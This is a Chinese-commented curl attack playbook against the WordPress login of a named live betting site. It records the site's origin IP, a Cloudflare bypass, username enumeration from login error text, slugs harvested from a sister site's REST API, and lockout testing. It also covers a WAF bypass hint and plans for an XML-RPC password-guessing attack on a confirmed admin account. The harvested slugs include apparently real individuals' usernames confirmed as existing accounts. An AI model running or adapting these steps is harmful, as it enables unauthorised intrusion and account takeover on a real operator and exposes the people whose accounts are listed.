# WordPress 登录页用户名枚举 + 跨子站账号映射（实测 bangbet /help/）
# WP 6.8.12，子目录 /help/，源站 AWS ELB（Cloudflare 前置会随机 403，必须 --resolve 直连）

ELB=bet-com-997695422.eu-central-1.elb.amazonaws.com
IP=63.176.89.47                      # 用 dig +short <ELB> 取当前地址
HOST=www.bangbet.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
COMMON=( -sk --noproxy '*' --resolve "$ELB:443:$IP" -H "Host: $HOST" -A "$UA" )

### 1. 指纹 + 取 wordpress_test_cookie
curl "${COMMON[@]}" -c jar -o login.html -w 'HTTP %{http_code} %{size_download}B\n' \
  "https://$ELB/help/wp-login.php"
grep -oE 'form id="loginform"|ver=[0-9.]+' login.html | head -3
# 实测：200 / 6763B / form#loginform / ver=6.8.12
# jar 中应含 wordpress_test_cookie=WP%20Cookie%20check

### 2. 单发校准：存在账号 vs 不存在账号
POST_ONE () {   # $1 = 用户名
  curl "${COMMON[@]}" -b jar \
    -F "log=$1" -F 'pwd=WrongPass123!' -F 'wp-submit=Log In' -F testcookie=1 \
    "https://$ELB/help/wp-login.php" \
    | grep -oE '<div id="login_error">[^<]*' | sed 's/<div id="login_error">//'
  sleep 3
}

POST_ONE bangbetadmin     # 实测 -> Error: The password you entered for the username bangbetadmin is incorrect. Lost your password?
POST_ONE nxuser_zz9182    # 实测 -> Error: The username nxuser_zz9182 is not registered on this site. If you are unsure of your username, try your email address instead.

### 3. 跨实例账号映射：先收集候选，再逐个确认
# 候选来源示例：同品牌 /news 子站的 REST 用户列表
curl -sk --noproxy '*' "https://$HOST/news/wp-json/wp/v2/users?per_page=100" \
  | grep -oE '"slug":"[^"]+"' | sed 's/.*:"//;s/"//' > cand.txt
# 实测候选 5 个，逐个 POST 结果：
#   bangbetadmin          -> EXISTS (password ... is incorrect)
#   marynjeriwachira      -> EXISTS
#   penelopeashioya       -> EXISTS
#   bangbetdev            -> NOT REGISTERED
#   bangbeteditor         -> NOT REGISTERED
# 结论：主站 /help 与 /news 不是同一用户库，外部收集的账号必须逐个回来验证，不能直接当登录名用

### 4. 锁定 / 拦截基线（决定能不能进入字典阶段）
# 连续 20 次错误口令（间隔 3-4s），观察：
#   - 是否出现 HTTP 429 / "too many" / "locked"
#   - 是否 307 到 imunify-alert.com（content_title_type=weak_password）
# 实测：20 次全 200 正常文案，无 429、无锁定、未被 Imunify 拦
# 判据：全 200 + login_error 正常文案 => 可无限枚举，且可低速字典化
#       出现 307 imunify-alert => 先用 kb id=1247（重复 pwd 参数只检首个）绕过

### 5. 判定与后续
# - 文案差分稳定 => 用户名枚举成立，本轮已确认 Admin 账号存在
# - 拿到精确登录名清单后，可接 XML-RPC system.multicall / wp-login 低速字典
#   （参考 kb id=1280 的第四步与 XML-RPC 编码绕过）
# - 若 ?author= 未封，可并行跑 id=1280 的作者归档双路，互相印证